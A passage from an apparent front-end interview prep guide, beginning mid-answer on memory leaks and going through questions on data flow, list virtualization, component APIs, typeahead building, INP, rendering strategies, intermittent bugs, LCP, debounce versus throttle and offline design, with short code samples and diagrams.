**1. Confirm it's a leak.** Symptom is *growth over time / repeated actions*, not a slow first load. Watch the **Performance monitor** for a JS heap / DOM node / listener count that climbs and never recovers after GC.

**2. Localize with heap snapshots.** Snapshot A → repeat the suspect action ×N (open/close a modal, navigate to a route and back) → snapshot B. Compare, and **filter to detached nodes** — detached DOM elements still referenced by JS are the classic front-end leak.

**3. Follow retainers.** Select the leaked object and read the **Retainers** tree to find the exact reference keeping it alive.

**4. Fix the root cause** — almost always one of:
- an **event listener** not removed on teardown,
- a **`setInterval`/`setTimeout`** never cleared,
- a **closure** capturing a detached node,
- an **unbounded cache** (`Map`/array that only grows),
- a **subscription** (store/observer) not unsubscribed.

```javascript
// leak: listener + interval survive the component
function mount(node) {
  const id = setInterval(poll, 1000);
  window.addEventListener('resize', onResize);
  return () => { clearInterval(id); window.removeEventListener('resize', onResize); }; // cleanup
}
```

**5. Verify** — repeat the snapshot loop; heap should return to baseline after GC.

### Q5. "Design the data flow for this component / feature." How do you reason about it?

Ask requirements first, then decide **who owns which state and how data moves.**

**1. Classify the state.** The key distinction: **server state** (data fetched from an API — needs caching, revalidation, loading/error states) vs **client state** (UI state: is the menu open, form input, selected tab). They're managed differently — don't stuff server data into a global client store as if it were local.

**2. Decide ownership and location.** Keep state as **local as possible** (colocate with the component that uses it); lift it only to the nearest common ancestor when siblings must share it; reach for global/context only for truly cross-cutting state (theme, auth). Prop-drilling three levels is fine; drilling eight says "use context."

**3. Data direction.** One-way data flow: state flows **down** as props, changes flow **up** as events/callbacks. Predictable and debuggable.

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 250" role="img" aria-label="State lives in the nearest common ancestor, props go down and events come up" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text x="200" y="15" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">One-way data flow</text>
  <rect x="120" y="34" width="160" height="46" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="200" y="53" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">common ancestor</text>
  <text x="200" y="70" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">owns shared state</text>
  <rect x="30" y="160" width="120" height="32" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="90.0" y="180.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">child A</text>
  <rect x="250" y="160" width="120" height="32" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <text x="310.0" y="180.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">child B</text>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="140.0,80.0 140.0,120.0 74.0,120.0 74.0,153.0"/>
  <path d="M74.0,160.0L70.0,153.0L78.0,153.0Z" fill="currentColor" fill-opacity=".75"/>
  <polyline fill="none" stroke="var(--accent)" stroke-width="2.2" points="106.0,160.0 106.0,136.0 160.0,136.0 160.0,87.0"/>
  <path d="M160.0,80.0L164.0,87.0L156.0,87.0Z" fill="var(--accent)"/>
  <polyline fill="none" stroke="currentColor" stroke-opacity=".75" stroke-width="1.6" points="260.0,80.0 260.0,120.0 326.0,120.0 326.0,153.0"/>
  <path d="M326.0,160.0L322.0,153.0L330.0,153.0Z" fill="currentColor" fill-opacity=".75"/>
  <polyline fill="none" stroke="var(--accent)" stroke-width="2.2" points="294.0,160.0 294.0,136.0 240.0,136.0 240.0,87.0"/>
  <path d="M240.0,80.0L244.0,87.0L236.0,87.0Z" fill="var(--accent)"/>
  <text x="66" y="124" text-anchor="end" font-size="11.5" fill="currentColor" fill-opacity=".85">props</text>
  <text x="200" y="154" text-anchor="middle" font-size="11.5" fill="var(--accent)">events up</text>
  <text x="334" y="124" text-anchor="start" font-size="11.5" fill="currentColor" fill-opacity=".85">props</text>
  <text x="200" y="220" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">Keep state local; lift it only when siblings share it.</text>
  <text x="200" y="237" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">Server data is separate: it needs caching and refetching.</text>
</svg>
```

**4. Server-state concerns.** Caching, **stale-while-revalidate**, dedupe concurrent requests, avoid **request waterfalls** (fetch in parallel, or lift the fetch up), optimistic updates where latency hurts. (Frameworks like React Query/SWR are examples of this pattern — name the *pattern*, not the library.)

**5. Name the tradeoff** — e.g. optimistic updates feel instant but need rollback on failure. Showing you separate server from client state is the senior signal here.

### Q6. "This list of 10,000 rows is janky." How do you make it smooth?

The root cause: rendering 10k DOM nodes blows the DOM size, layout, and memory budgets, and re-rendering/scrolling them stalls the main thread.

**1. Virtualize (windowing) — the main fix.** Render only the ~20 rows in (and just around) the viewport, absolutely positioned inside a tall spacer sized to the full list; swap row contents as the user scrolls. 10k nodes → ~30 nodes. (react-window/virtual libraries are examples; the *technique* is the point.)

```
viewport ┌──────────┐   only these rows exist in the DOM;
         │ row 118  │   a spacer div provides the full scroll height,
         │ row 119  │   rows recycle as you scroll
         │ row 120  │
         └──────────┘
```

```svg
<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 400 262" role="img" aria-label="A tall spacer stands for all 10,000 rows while only the rows near the viewport exist in the DOM" font-family="system-ui,-apple-system,'Segoe UI',Roboto,sans-serif">
  <text x="200" y="15" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">Virtualization: render only what shows</text>
  <rect x="40" y="34" width="130" height="190" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2" stroke-dasharray="4 3"/>
  <text x="105" y="62" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">spacer</text>
  <text x="105" y="204" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">spacer</text>
  <rect x="48" y="88" width="114" height="24" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="105.0" y="104.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">row 118</text>
  <rect x="48" y="118" width="114" height="24" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="105.0" y="134.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">row 119</text>
  <rect x="48" y="148" width="114" height="24" rx="6" fill="var(--accent)" fill-opacity="0.25" stroke="var(--accent)" stroke-width="1.5"/>
  <text x="105.0" y="164.2" text-anchor="middle" font-size="12.5" font-weight="600" fill="currentColor">row 120</text>
  <rect x="28" y="80" width="154" height="98" rx="6" fill="currentColor" fill-opacity="0.08" stroke="currentColor" stroke-opacity=".5" stroke-width="1.2"/>
  <polyline fill="none" stroke="var(--accent)" stroke-width="2.2" points="216.0,128.0 189.0,128.0"/>
  <path d="M182.0,128.0L189.0,124.0L189.0,132.0Z" fill="var(--accent)"/>
  <text x="222" y="118" text-anchor="start" font-size="12.5" font-weight="600" fill="currentColor">viewport</text>
  <text x="222" y="134" text-anchor="start" font-size="11.5" fill="var(--accent)">about 20 real rows,</text>
  <text x="222" y="150" text-anchor="start" font-size="11.5" fill="var(--accent)">reused as you scroll</text>
  <text x="222" y="48" text-anchor="start" font-size="12.5" font-weight="600" fill="currentColor">full scroll height</text>
  <text x="222" y="64" text-anchor="start" font-size="11.5" fill="currentColor" fill-opacity=".85">sized for 10,000 rows</text>
  <text x="200" y="250" text-anchor="middle" font-size="11.5" fill="currentColor" fill-opacity=".85">10k DOM nodes become about 30.</text>
</svg>
```

**2. Cheapen scroll handling.** Scroll fires constantly — **throttle** work to once per frame with `requestAnimationFrame`, and mark scroll/touch listeners **`passive`** so they don't block scrolling.

**3. Avoid layout thrashing.** Don't read layout (`offsetTop`) and write style in an interleaved loop per row — batch reads then writes.

**4. Reduce per-row cost.** Memoize rows so unchanged ones don't re-render; keep row markup light; avoid per-row expensive work (heavy shadows/filters that force repaints).

**5. If filtering/sorting is slow,** debounce the input and consider doing heavy computation in a **Web Worker** off the main thread.

Verify with the Performance panel: frames back under ~16.6ms, no long tasks on scroll.

### Q7. "Design a reusable component's API." What makes a good one?

Requirements first, then design for the **simplest thing that composes well** — resist over-flexibility.

Principles to state:

- **Sensible defaults, minimal required props.** It should work with almost nothing passed; complexity is opt-in.
- **Composition over configuration.** Prefer `children`/slots over a boolean prop for every variation. Ten booleans (`isPrimary`, `hasIcon`, `isLoading`, `isCompact`...) is the smell; compound components or `children` scale better.
- **Controlled *and* uncontrolled.** Let the parent own state via `value`/`onChange` (controlled) *or* let the component manage its own with `defaultValue` (uncontrolled). Supporting both is what makes inputs reusable.
- **Predictable one-way data flow** — value in via props, changes out via callbacks.
- **Escape hatches** — forward `className`/`style`/refs and spread unknown props so consumers can extend without you anticipating every need.
- **Accessible by default** — correct roles, labels, keyboard behaviour, focus management baked in, so every consumer isn't re-solving it.

```javascript
// boolean explosion (bad) vs composition (good)
<Button isPrimary isLarge hasLeftIcon icon={<Save/>} isLoading />
<Button variant="primary" size="lg"><Save/> Save</Button>
```

Name the tradeoff: more flexibility = larger surface area to maintain and document. The senior move is asking "who uses this and how" before designing, and choosing the *smallest* API that meets it.

### Q8. Walk through a machine-coding round: build a typeahead/autocomplete.

Announce your plan before coding, build incrementally, narrate tradeoffs.

**1. Clarify** (30 seconds, but do it): remote or local data? How many results? Keyboard nav required? Debounce needed? Accessibility expectations?

**2. Skeleton first** — an input + a results list, wired to state. Get *something* rendering, then layer features.

**3. Core behaviour:**
- **Debounce** the input (~250ms) so you don't fire a request per keystroke.
- **Cancel stale requests** with `AbortController` so an earlier slow response can't overwrite a newer one (the out-of-order race is the classic bug they're watching for).
- Handle **loading / empty / error** states — not just the happy path.

```javascript
let controller;
const onInput = debounce(async (q) => {
  controller?.abort();
  controller = new AbortController();
  try {
    const res = await fetch(`/api/search?q=${encodeURIComponent(q)}`, { signal: controller.signal });
    render(await res.json());
  } catch (e) { if (e.name !== 'AbortError') showError(); }
}, 250);
```

**4. Accessibility & keyboard** — arrow keys to move the highlight, Enter to select, Escape to close; `role="combobox"`/`listbox`, `aria-activedescendant`. This is a big differentiator most candidates skip.

**5. Polish if time** — click-outside to close, highlight the matched substring, avoid re-fetching the same query.

The grading is as much *how you work* — plan, incremental commits, talking through the race condition and a11y — as the finished widget.

### Q9. How do you reason out loud effectively in a front-end interview?

The interviewer grades your *reasoning*, and silent thinking gives them nothing to grade. Structure the narration:

- **Restate and clarify.** "So it's slow on mobile, first load — is that LCP or interaction?" Shows you don't solve the wrong problem.
- **State your approach before diving.** "I'll measure first with the Network waterfall, then attribute LCP." Gives the interviewer a chance to redirect early.
- **Narrate hypotheses, not just conclusions.** "The long TTFB suggests the server or a cache miss, not the front end — let me confirm before optimizing images." They see you reason from evidence.
- **Name tradeoffs explicitly.** "Inlining critical CSS speeds first paint but that CSS can't be cached separately — worth it for above-the-fold only." This is the senior tell.
- **Signpost breadth then depth.** "There are load-time and runtime causes; I'll cover both quickly then go deep where you want."
- **Admit uncertainty honestly.** "I'm not sure of the exact INP threshold, but it's a couple hundred ms — the principle is keep interactions fast." Better than bluffing.

The anti-patterns: going silent, jumping to a fix, or reciting a memorized list without connecting it to *this* problem.

### Q10. "The page loads fast but feels sluggish to interact with." What's happening?

Loading and interactivity are **separate axes** — good load metrics (LCP/FCP) with bad **INP** points squarely at the **main thread being blocked during interactions**, not at the network.

Likely causes and the reasoning:

- **Long tasks on the main thread.** A big JS chunk parsing/executing, an expensive event handler, or heavy synchronous work means the event loop can't process input promptly — clicks/taps feel laggy. This is exactly what INP measures.
- **Hydration cost** (SSR apps). The HTML painted fast (great LCP) but the page isn't wired up until the framework hydrates — a **TTI gap** where it *looks* ready but doesn't respond.
- **Layout thrashing / forced reflow** in handlers — reading layout after writing in a loop, stalling the frame.
- **Un-throttled high-frequency handlers** (scroll/mousemove/input doing heavy work every event).

Diagnose with the **Performance panel** (record an interaction, find the long task) and INP field data. Fixes: **break up long tasks** (yield to the event loop, `scheduler.postTask`), move CPU work to a **Web Worker**, defer/reduce hydration (islands/partial hydration), debounce/throttle handlers, and code-split so less JS executes up front. The key insight to voice: *fast to look at ≠ fast to use*, and they're fixed differently.

### Q11. "Which rendering strategy would you choose for this app?" How do you answer?

Don't name one — ask what the app *needs*, then map requirements to CSR/SSR/SSG/ISR and state the tradeoff.

| Strategy | HTML made | Best for | Cost |
|---|---|---|---|
| **CSR** | In the browser | Highly interactive app behind a login (dashboard) | Slow first paint, SEO weak |
| **SSR** | Per request, server | Dynamic + SEO + fast FCP (feed, marketplace) | Server cost, **hydration** gap |
| **SSG** | At build time | Mostly-static content (docs, marketing, blog) | Rebuild to update |
| **ISR** | Build + revalidate | Large mostly-static sites needing periodic freshness | Some staleness window |

Reasoning to voice:

- **Does it need SEO / fast first paint?** → server-render (SSR/SSG), not pure CSR.
- **How dynamic / personalized is the content?** Per-user → SSR; global and rarely-changing → SSG; big but periodically-updated → ISR.
- **How interactive?** Heavy app behind auth where SEO/first-paint don't matter → CSR is simplest.

Then name the sting in the tail: **SSR/SSG need hydration**, which ships JS and creates a TTI gap where the page looks ready but isn't interactive — mitigated by **streaming SSR** and **islands/partial hydration**. Most real apps are a **mix** (static marketing pages SSG, dashboard CSR, feed SSR). Showing you'd choose *per route* by requirement is the senior answer.

### Q12. "Users report the app breaks intermittently, only sometimes." How do you approach an intermittent bug?

Intermittent = **state-, timing-, or environment-dependent**. The plan is to *make it deterministic* before fixing.

**1. Gather data on the variance.** When does it happen — after some navigation sequence, on slow networks, for certain users/data, in a specific browser? Pull error-tracking (with source maps) for stack traces and breadcrumbs; look for a common thread.

**2. Form hypotheses by category:**
- **Race conditions** — out-of-order async responses (a slow request overwriting a newer one), missing `AbortController`. Reproduce by throttling the network.
- **Timing/event-loop** — code assuming an order of microtasks/callbacks that isn't guaranteed.
- **State leakage** — a stale cache, a Service Worker serving old assets, leftover state between navigations.
- **Data-shape** — a null/empty/huge field only some users have.
- **Environment** — a specific browser/extension/locale/timezone.

**3. Reproduce deterministically** — throttle to Slow 4G, seed the exact data shape, script the navigation sequence, test the specific browser. The Network and Performance panels plus conditional breakpoints pin the trigger.

**4. Fix and verify under the triggering condition** — e.g. add request cancellation for the race, guard the null field — then confirm it holds under throttling/repetition, not just once. The signal is treating "sometimes" as a variable to control, not bad luck.

### Q13. "Walk me through optimizing LCP specifically."

LCP = time to render the **largest content element** in the viewport (hero image, headline block); target ≤2.5s. Optimize its *whole chain*, in order:

**1. Measure & identify the LCP element.** Lighthouse / the Performance panel tell you *which* element it is and where the time went (TTFB → resource load → render delay).

**2. Attack whichever segment dominates:**
- **Slow TTFB** → faster origin, CDN/edge caching, `Cache-Control`. Can't paint before the HTML arrives.
- **Late resource discovery** → **`preload`** the LCP image/font so the browser fetches it early instead of discovering it deep in parsing; `preconnect` to its origin.
- **Render-blocking CSS/JS** → inline critical CSS, `defer`/`async` scripts so first paint isn't gated.
- **Oversized LCP image** → right-sized responsive `srcset`, modern format (AVIF/WebP), and **don't lazy-load the LCP image** (a classic mistake — `loading=lazy` on the hero delays LCP).
- **Client-render delay** → if the LCP element is rendered by JS, that JS is now on the critical path → SSR/SSG it or reduce the blocking bundle.

**3. Prevent CLS while you're there** — reserve the element's space (width/height) so improving LCP doesn't trade for layout shift.

**4. Verify with field/RUM data**, not just lab — LCP is a real-user metric. The structure — *identify the element, find the slow segment, fix that segment* — is what they're grading.

### Q14. "How would you choose between debounce and throttle here?" 

Both rate-limit a high-frequency event; the choice depends on **whether you want the trailing result or a steady cadence.**

- **Debounce** — wait until the event *stops* firing for N ms, then run once. Use when you only care about the **final** state: search-as-you-type (fire the request when typing pauses), resize-end recalculation, autosave after edits stop.
- **Throttle** — run at most once per N ms **while** the event fires. Use when you want **regular updates during** a continuous stream: scroll position tracking, drag/mousemove, progress updates. Best paired with `requestAnimationFrame` so it aligns to frames.

```javascript
searchInput.addEventListener('input', debounce(fetchResults, 250));   // only the last query
window.addEventListener('scroll', throttle(updateHeader, 100), { passive: true }); // steady during scroll
```

The reasoning to voice: "Do I need the value *after activity settles* (debounce) or *steadily during activity* (throttle)?" For search, debounce — you'd waste requests otherwise. For a scroll-linked UI, throttle — debounce would make it update only when scrolling stops, which feels dead. Naming the *passive* listener for scroll is a nice extra signal.

### Q15. "Design an offline-capable / resilient front end." How do you think about it?

Requirements first — *what* must work offline (read cached content? queue writes? just fail gracefully?) — then layer the browser primitives.

**1. Cache the app shell** with a **Service Worker** — intercept requests and serve the HTML/JS/CSS shell from the **Cache API** (cache-first for the shell, so the app boots offline).

**2. Data strategy per resource:**
- **Read** — cache API responses; **stale-while-revalidate** (serve cached instantly, refresh in the background).
- **Write** — you can't reach the server offline, so **queue** mutations (in **IndexedDB**) and replay them via **Background Sync** when connectivity returns; show optimistic UI meanwhile.

**3. Store appropriately** — **IndexedDB** for structured/large offline data (async, off the critical path), not localStorage (sync, ~5MB, strings). Cache API for responses.

**4. Detect and communicate state** — `navigator.onLine` + `online`/`offline` events; show an offline banner and disable actions that truly need the network.

**5. Handle conflicts** — when queued writes replay, the server state may have changed; decide last-write-wins vs merge vs prompt.

Name the tradeoffs: Service Workers add real complexity and cache-invalidation risk (a stale SW serving old assets is a common "why won't it update" bug), and offline write-sync needs conflict handling. Scope it to what the product actually needs rather than gold-plating.

### Q16. What's your general framework for any front-end scenario question you haven't seen before?

A reusable skeleton that works whether they ask about perf, design, debugging, or architecture:

**1. Clarify.** Restate the problem and pin down scope, requirements, and constraints. "Slow on what — load or interaction? Which device?" / "This component is used where, by whom?" Never solve the wrong problem.

**2. Establish the approach — measure/observe before acting.** For perf/debugging: "I'd get evidence first — the waterfall / a profile / a heap snapshot." For design: "I'd nail requirements and data shape first." This one move separates senior from junior.

**3. Map breadth, then go deep.** Lay out the landscape quickly (the categories of cause, the options), then dive where the evidence — or the interviewer — points.

**4. Act, and connect fix to cause.** Apply the *matching* fix, not a memorized list. "The bottleneck is a long task, so I break it up / offload to a Worker" — cause → fix.

**5. State tradeoffs and verify.** Every real decision has a cost — name it ("optimistic updates need rollback"; "SSR adds hydration cost") — and say how you'd confirm it worked (metric moved, snapshot returned to baseline).

**6. Think out loud throughout.** The reasoning *is* the answer.

If you internalize just this — clarify, measure, breadth-then-depth, cause-matched fix, tradeoffs, out loud — you can handle a scenario you've never seen, which is exactly what the round tests.
